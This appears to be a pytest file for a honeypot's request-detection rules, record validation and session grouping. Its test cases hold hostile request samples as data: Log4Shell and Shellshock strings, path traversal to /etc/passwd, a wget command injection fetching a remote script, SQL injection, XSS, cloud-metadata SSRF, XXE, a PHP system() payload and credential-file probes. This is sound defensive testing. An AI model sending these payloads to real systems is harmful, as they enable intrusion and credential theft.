"""Detection rules, session grouping and the record checks."""

from __future__ import annotations

import json
import os
import time

import pytest

from honeypot import checks, rules

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
RULES = rules.load()


def row(method="GET", path="/", query=None, headers=(), body=None, **kw):
    r = {"ts": time.time(), "listener": "http", "src_ip": "198.51.100.7", "src_port": 40000, "method": method,
         "path": path, "query": query, "route": "/{unmatched}", "status": 404, "auth": "none",
         "headers_json": json.dumps([list(h) for h in headers]), "body_sample": body, "canary": None,
         "session_id": "ab" * 8, "rules_version": RULES.version}
    r["src_ip"] = "8.8.4.4"
    r.update(kw)
    r["rules_json"] = json.dumps(RULES.match(r))
    return r


def ids(**kw):
    return [m["id"] for m in RULES.match(row(**kw))]


def test_rule_file_follows_its_schema():
    import jsonschema
    doc = json.load(open(rules.PATH, encoding="utf-8"))
    schema = json.load(open(os.path.join(ROOT, "schemas", "cygne-rules-1.json"), encoding="utf-8"))
    jsonschema.Draft202012Validator(schema).validate(doc)


@pytest.mark.parametrize("rule,kw", [
    ("HP-0001", dict(headers=[("User-Agent", "${jndi:ldap://203.0.113.9/a}")])),
    ("HP-0001", dict(query="x=$%7B$%7Blower:j%7Dndi:ldap://203.0.113.9/a%7D")),
    ("HP-0002", dict(headers=[("User-Agent", "() { :; }; /bin/bash -c id")])),
    ("HP-0003", dict(path="/cgi-bin/.%2e/.%2e/.%2e/bin/sh")),
    ("HP-0004", dict(path="/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php")),
    ("HP-0005", dict(path="/index.php", query="s=/index/\\think\\app/invokefunction&function=call_user_func_array")),
    ("HP-0006", dict(path="/index.php", query="%ADd+allow_url_include%3d1")),
    ("HP-0010", dict(path="/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp")),
    ("HP-0012", dict(path="/remote/fgt_lang", query="lang=/../../../..//////////dev/cmdb/sslvpn_websession")),
    ("HP-0014", dict(path="/cgi-bin/luci/;stok=/locale", query="form=country")),
    ("HP-0100", dict(path="/app/.env")), ("HP-0100", dict(path="/.env.production")),
    ("HP-0101", dict(path="/.git/config")), ("HP-0102", dict(path="/.aws/credentials")),
    ("HP-0103", dict(path="/actuator/env")), ("HP-0110", dict(path="/a", query="f=..%2f..%2fetc%2fpasswd")),
    ("HP-0111", dict(path="/x", query="ip=1;wget%20http://203.0.113.9/a.sh")),
    ("HP-0112", dict(path="/x", query="id=1'%20or%201=1")), ("HP-0112", dict(path="/x", query="id=1+union+select+1,2")),
    ("HP-0113", dict(path="/x", query="q=%3Cscript%3Ealert(1)")),
    ("HP-0114", dict(path="/x", query="url=http://169.254.169.254/latest/meta-data/")),
    ("HP-0115", dict(method="POST", body=b'<!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]>')),
    ("HP-0116", dict(method="POST", body=b"<?php system('id');")),
    ("HP-0120", dict(method="POST", path="/wp-login.php")), ("HP-0121", dict(method="POST", path="/login")),
    ("HP-0121", dict(path="/admin", headers=[("Authorization", "Basic admin:masked:5:0123456789abcdef")])),
    ("HP-0130", dict(canary="replayed")), ("HP-0140", dict(route="/{proxy}")), ("HP-0150", dict(path="/api/tags")),
])
def test_rules_match(rule, kw):
    assert rule in ids(**kw)


@pytest.mark.parametrize("kw", [
    dict(path="/"), dict(path="/docs"), dict(path="/pricing", query="plan=team&utm_source=mail"), dict(path="/login"),
    dict(path="/environment"), dict(path="/shellfish.html"), dict(path="/search", query="q=union+station+select+cafe"),
    dict(path="/", headers=[("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko)"),
                            ("Accept", "text/html,application/xhtml+xml;q=0.9,*/*;q=0.8"),
                            ("Cookie", "theme=dark; id=4")]),
])
def test_ordinary_requests_match_nothing(kw):
    assert ids(**kw) == []


def test_rules_are_fast_on_hostile_input():
    t = time.time()
    for text in ("${" * 1000, "../" * 1300, "'" * 4000, "union " * 700, "/**/" * 1000, "<svg" * 1000, "${j${" * 800):
        ids(path="/" + text, query=text, body=text.encode() * 4, headers=[("A", text)] * 4)
    assert time.time() - t < 5


def check(r, **kw):
    return checks.check_record(r, RULES, kw.pop("now", time.time()), **kw)


def test_a_good_record_passes():
    assert check(row(path="/.env")) == []


@pytest.mark.parametrize("change,reason", [
    ({"src_ip": "10.0.0.4"}, "source_address"), ({"src_ip": "nonsense"}, "source_address"),
    ({"src_port": None}, "connection"), ({"ts": time.time() + 4000}, "time"), ({"ts": time.time() - 9e5}, "time"),
    ({"status": "404"}, "schema"), ({"session_id": None}, "schema"), ({"attempted_user": "a@b.example"}, "email"),
])
def test_bad_records_are_held(change, reason):
    r = row()
    r.update(change)
    assert reason in check(r)


def test_changed_evidence_fails_the_rule_rerun():
    r = row(path="/.env")
    r["path"] = "/index.html"
    assert check(r) == ["rule_rerun"]


def test_duplicates_and_test_passwords():
    seen, r = checks.Seen(), row()
    assert check(r, seen=seen) == [] and check(r, seen=seen) == ["duplicate"]
    assert check(row(body=b"zz-Probe-1"), test_passwords=["zz-Probe-1"]) == [checks.PRIVATE]


def test_masked_email_passes():
    assert check(row(attempted_user="*@corp.example")) == []


def test_sessions():
    s = checks.Sessions(gap_s=100)
    a = s.id_for("1.1.1.1", "f", 0)
    assert s.id_for("1.1.1.1", "f", 90) == a and s.id_for("1.1.1.1", "g", 90) != a
    assert s.id_for("1.1.1.1", "f", 180) == a and s.id_for("1.1.1.1", "f", 400) != a
